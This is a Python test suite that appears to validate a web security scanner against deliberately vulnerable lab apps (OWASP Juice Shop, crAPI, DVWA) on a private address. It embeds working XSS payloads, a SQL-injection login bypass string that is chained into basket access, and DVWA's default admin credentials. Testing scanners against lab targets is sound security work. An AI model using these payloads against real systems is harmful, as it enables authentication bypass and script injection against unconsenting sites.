"""
Live Lab Validation Suite for Dual-Plane Remediations:
1. Live Hybrid DOM Verification against OWASP Juice Shop (:3000) Angular SPA.
2. Live Arazzo Multi-Step Workflow Execution against OWASP Juice Shop (:3000).
3. Live Frontier Exploration + Semantic Prioritization against OWASP crAPI (:8888).
"""

import sys
import os
import json
import unittest

sys.path.insert(0, os.path.abspath(os.path.join(os.path.dirname(__file__), "..")))

from core.browser.browser_engine import BrowserEngine
from core.logic_auditor.models import (
    ContextEnvelope,
    DynamicTestPlan,
    VerificationOracle,
)
from core.logic_auditor.scalpel_engine import ScalpelEngine
from core.logic_auditor.workflow_chainer import ArazzoWorkflow, ArazzoStep
from core.logic_auditor.auditor import LogicAuditor


class TestLiveDualPlaneRemediations(unittest.IsolatedAsyncioTestCase):
    async def test_01_live_hybrid_dom_verification_juice_shop(self):
        """
        Verify Hybrid DOM Verification against live OWASP Juice Shop (:3000):
        - Raw HTTP GET /rest/products/search?q=... returns JSON without the payload.
        - Playwright BrowserEngine navigates to /#/search?q=... and confirms unescaped DOM canary.
        """
        browser = BrowserEngine(headless=True, timeout_ms=15000)
        scalpel = ScalpelEngine(browser_engine=browser)
        try:
            payload = '<iframe src=javascript:alert(999111)>'
            envelope = ContextEnvelope(
                envelope_id="live_js_search_01",
                source="browser",
                client_state={"url": "http://192.168.200.129:3000/#/search"},
                request={
                    "method": "GET",
                    "url": "http://192.168.200.129:3000/rest/products/search?q=apple",
                    "path": "/rest/products/search",
                    "query_params": {"q": "apple"},
                },
                response={
                    "status_code": 200,
                    "body_sample": '{"status":"success","data":[]}',
                },
            )
            test_plan = DynamicTestPlan(
                plan_id="live_dom_01",
                vulnerability_family="client_side_dom_injection",
                target_parameter="q",
                rationale="Angular search route renders query parameter into DOM",
                payload=payload,
                oracle=VerificationOracle(
                    oracle_type="contains",
                    expected_value="999111",
                ),
            )

            hyp, finding = await scalpel.execute_test_plan_async(envelope, test_plan)
            self.assertIsNotNone(hyp)
            self.assertEqual(hyp.verdict, "confirmed", f"Expected confirmed DOM finding, got {hyp.verdict}: {hyp.evidence}")
            self.assertIsNotNone(finding)
            self.assertEqual(finding.workflow_id, "hybrid_dom_verification")
            self.assertIn("999111", finding.proof_of_concept)
        finally:
            await scalpel.aclose()
            await browser.close_runtime()

    async def test_02_live_arazzo_workflow_juice_shop(self):
        """
        Verify ArazzoWorkflow execution against live OWASP Juice Shop (:3000):
        - Step 1: POST /rest/user/login -> captures authentication.bid
        - Step 2: GET /rest/basket/{$steps.login_step.outputs.bid} -> verifies live dynamic binding.
        """
        scalpel = ScalpelEngine()
        try:
            workflow = ArazzoWorkflow(
                workflow_id="live_js_basket_chain",
                description="Authenticate and retrieve dynamically bound basket ID",
                steps=[
                    ArazzoStep(
                        step_id="login_step",
                        operation_id="POST:/rest/user/login",
                        url="http://192.168.200.129:3000/rest/user/login",
                        method="POST",
                        request_body={"email": "admin@juice-sh.op' OR 1=1--", "password": "x"},
                        identity="anonymous",
                        output_mappings={
                            "bid": "body.authentication.bid",
                            "token": "body.authentication.token",
                        },
                    ),
                    ArazzoStep(
                        step_id="fetch_basket",
                        operation_id="GET:/rest/basket/{id}",
                        url="http://192.168.200.129:3000/rest/basket/{$steps.login_step.outputs.bid}",
                        method="GET",
                        headers={"Authorization": "Bearer {$steps.login_step.outputs.token}"},
                        identity="active_user",
                        depends_on=["login_step"],
                    ),
                ],
            )
            envelope = ContextEnvelope(
                envelope_id="live_js_basket_env",
                request={"method": "GET", "url": "http://192.168.200.129:3000/rest/basket/1", "path": "/rest/basket/1"},
                response={"status_code": 200, "body_sample": "{}"},
            )
            test_plan = DynamicTestPlan(
                plan_id="live_arazzo_01",
                vulnerability_family="broken_object_level_authorization",
                target_parameter="id",
                rationale="Verify dynamic basket ID chaining across Arazzo workflow steps",
                payload="1",
                oracle=VerificationOracle(
                    oracle_type="state_mutation",
                    expected_value="success",
                ),
                arazzo_workflow=workflow,
            )

            hyp, finding = await scalpel.execute_test_plan_async(envelope, test_plan)
            self.assertIsNotNone(hyp)
            self.assertEqual(hyp.verdict, "confirmed", f"Expected confirmed workflow, got {hyp.verdict}: {hyp.evidence}")
            self.assertIsNotNone(finding)
            self.assertIn("/rest/basket/", finding.proof_of_concept)
            self.assertIn("curl", finding.executable_reproduction)
        finally:
            await scalpel.aclose()

    async def test_03_live_crapi_exploration_and_prioritization(self):
        """
        Verify BrowserEngine explores live crAPI (:8888) and Semantic Frontier Prioritization
        ranks discovered API/UI operations structurally.
        """
        browser = BrowserEngine(headless=True, timeout_ms=15000, max_pages_ceiling=5)
        try:
            res = await browser.explore("http://192.168.200.129:8888/", max_actions=5)
            self.assertGreaterEqual(len(res.discovered_operations), 1)

            auditor = LogicAuditor(target_url="http://192.168.200.129:8888/")
            envelopes = []
            for idx, op in enumerate(res.discovered_operations):
                envelopes.append(ContextEnvelope(
                    envelope_id=f"crapi_op_{idx}",
                    request={
                        "method": getattr(op, "method", "GET"),
                        "url": getattr(op, "url", "http://192.168.200.129:8888/"),
                        "path": getattr(op, "path", "/"),
                    },
                    response={"status_code": 200, "body_sample": "{}"},
                ))
            prioritized = auditor.prioritize_and_stratify_candidates(envelopes, max_candidates=10)
            self.assertGreaterEqual(len(prioritized), 1)
        finally:
            await browser.close_runtime()

    async def test_04_live_hybrid_dom_verification_dvwa(self):
        """
        Verify Hybrid DOM Verification against live DVWA (:8091) DOM XSS (/vulnerabilities/xss_d/):
        - Raw HTTP response is static PHP template (does not reflect `default` parameter).
        - Playwright BrowserEngine executes client-side JS and catches the DOM XSS alert + canary.
        """
        browser = BrowserEngine(headless=True, timeout_ms=15000)
        scalpel = ScalpelEngine(browser_engine=browser)
        try:
            # Authenticate browser runtime to DVWA and set security=low
            page, context = await browser.get_or_create_runtime(
                "http://192.168.200.129:8091/login.php",
                credentials={"username": "admin", "password": "password"},
            )
            await browser._navigate(page, "http://192.168.200.129:8091/login.php")
            await page.fill("input[name='username']", "admin")
            await page.fill("input[name='password']", "password")
            await page.click("input[type='submit']")
            await browser._settle_action(page)
            await context.add_cookies([{"name": "security", "value": "low", "url": "http://192.168.200.129:8091/"}])

            # Extract session cookie for Scalpel raw HTTP baseline check
            cookies = await context.cookies("http://192.168.200.129:8091/")
            cookie_hdr = "; ".join(f"{c['name']}={c['value']}" for c in cookies)
            scalpel.session_headers["Cookie"] = cookie_hdr

            payload = "<img src=x onerror=alert(888222)>"
            envelope = ContextEnvelope(
                envelope_id="live_dvwa_dom_01",
                source="browser",
                client_state={"url": "http://192.168.200.129:8091/vulnerabilities/xss_d/?default=English"},
                request={
                    "method": "GET",
                    "url": "http://192.168.200.129:8091/vulnerabilities/xss_d/?default=English",
                    "path": "/vulnerabilities/xss_d/",
                    "query_params": {"default": "English"},
                    "headers": {"Cookie": cookie_hdr},
                },
                response={
                    "status_code": 200,
                    "body_sample": "<select name='default'></select>",
                },
            )
            test_plan = DynamicTestPlan(
                plan_id="live_dvwa_dom_01",
                vulnerability_family="client_side_dom_injection",
                target_parameter="default",
                rationale="Client-side JS reads query parameter and writes unsanitized HTML into DOM",
                payload=payload,
                oracle=VerificationOracle(
                    oracle_type="contains",
                    expected_value="888222",
                ),
            )

            hyp, finding = await scalpel.execute_test_plan_async(envelope, test_plan)
            self.assertIsNotNone(hyp)
            self.assertEqual(hyp.verdict, "confirmed", f"Expected confirmed DVWA DOM XSS, got {hyp.verdict}: {hyp.evidence}")
            self.assertIsNotNone(finding)
            self.assertEqual(finding.workflow_id, "hybrid_dom_verification")
            self.assertIn("888222", finding.proof_of_concept)
        finally:
            await scalpel.aclose()
            await browser.close_runtime()


if __name__ == "__main__":
    unittest.main()
